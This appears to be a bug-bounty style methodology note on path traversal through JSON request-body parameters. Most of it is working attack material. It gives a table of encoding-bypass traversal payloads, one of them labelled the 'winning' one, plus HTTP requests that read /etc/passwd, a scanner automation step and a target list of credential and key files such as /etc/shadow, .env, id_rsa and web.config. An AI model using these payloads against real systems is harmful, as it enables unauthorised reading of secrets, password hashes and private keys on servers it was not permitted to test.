# JSON Body Parameter Path Traversal with Encoding Bypass

## Overview

Path traversal in JSON body params — underreported arbitrary file read class. Buried in structured payload vs query/form → automated scanners skip.

Severity: **P2–P3** (arbitrary file read). Escalates when traversal reaches secrets, creds, private keys.

Winning payload: mixed separators (`..\\//`) + null-byte (`\;%00`) + sufficient depth → bypasses validators handling encodings individually but failing on composites.

---

## Indicators of Vulnerability

- `Content-Type: application/json` with keys like `page`, `path`, `file`, `template`, `include`, `resource`, `doc`, `view`, `module`, `src`
- Value resembles relative path (e.g., `"file": "reports/summary"`)
- Response returns rendered file content, or response time/size changes when value altered
- Errors reference filesystem paths

---

## Exploitation Methodology

1. Proxy via Caido. Flag every request: `Content-Type: application/json` + JSON value resembles filename/path.
2. Confirm param reflects in/influences response before traversal.
3. Canonical traversal first: `"file": "../../../etc/passwd"`
4. Escalate through encoding variants. Mixed-separator + null-byte most likely to defeat custom validation.
5. Automate with Caido Automate: mark JSON value as payload position. Load `SecLists/Fuzzing/LFI/LFI-Jhaddix.txt`. Match: `root:`, `[extensions]`, `[fonts]`, `[Mail]`.

---

## Payload Variants

| # | Payload | Bypass rationale |
|---|---------|-----------------|
| 1 | `../../../etc/passwd` | Canonical baseline |
| 2 | `..\\//..\\//..\\//{file}\;%00` | **Winning**: mixed separators + null-byte ext strip |
| 3 | `..\\//../\\//../\\//etc/passwd` | Mixed separators only |
| 4 | `..%2F..%2F..%2Fetc%2Fpasswd` | URL-encoded `/` |
| 5 | `..%252F..%252F..%252Fetc%252Fpasswd` | Double URL encode |
| 6 | `%252e%252e%252f%252e%252e%252fetc%252fpasswd` | Fully double-encoded |
| 7 | `../../../etc/passwd%00` | Null-byte truncation (PHP/older) |
| 8 | `../../../etc/passwd%00.jpg` | Null-byte + ext (allowlist bypass) |
| 9 | `....//....//....//etc/passwd` | Path-norm bypass — `....//` collapses to `../` |
| 10 | `..;/..;/..;/etc/passwd` | Semicolon separator |
| 11 | `..\..\..\..\windows\win.ini` | Windows backslash |
| 12 | `..\\//..\\//..\\/windows\win.ini` | Windows + mixed |

> **Winning payload** (`..\\//` + `\;%00`): mixed-separator exploits `\\` vs `/` normalization inconsistency. Trailing `\;%00`: semicolon = alt path delimiter on some systems; null byte truncates server-appended extension.

---

## Example Requests

```http
POST /api/documents/render HTTP/1.1
Host: target.example.com
Content-Type: application/json
Authorization: Bearer <token>

{
  "file": "../../../etc/passwd"
}
```

Winning payload:
```http
POST /api/documents/render HTTP/1.1
Host: target.example.com
Content-Type: application/json
Authorization: Bearer <token>

{
  "file": "..\\//..\\//..\\/etc/passwd\;%00"
}
```

```http
HTTP/1.1 200 OK
Content-Type: text/html

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

---

## Validation and Impact

```
# Linux: grep "root:" in response body
# Windows: grep "[extensions]" or "[fonts]" in response body
```

High-value escalation targets:
```
/etc/shadow                         # password hashes
/proc/self/environ                  # process environment — secrets
/proc/self/cmdline
/app/.env                           # API keys, DB credentials
~/.ssh/id_rsa
C:\windows\win.ini                  # baseline Windows confirmation
C:\inetpub\wwwroot\web.config       # DB connection strings
C:\Users\Administrator\.ssh\id_rsa
```

---

## Key Takeaways

1. **JSON body params = scanner blind spot.** Manually inspect every JSON key with path-like value.
2. **Mixed-separator + null-byte = primary bypass.** `..\\//..\\//..\\//{file}\;%00` exploits norm inconsistency + ext-stripping.
3. **Single encoding variants fail on modern frameworks.** Double-encoded (`%252F`) and `....//` cover different validation logic.
4. **Depth matters:** start `../../..`, increase if app root deeply nested.
5. **Null-byte termination** (`%00`, `%00.jpg`) still relevant for PHP/ext-appending frameworks.
6. **Confirm with benign file** (`/etc/passwd`, `win.ini`) before targeting secrets.
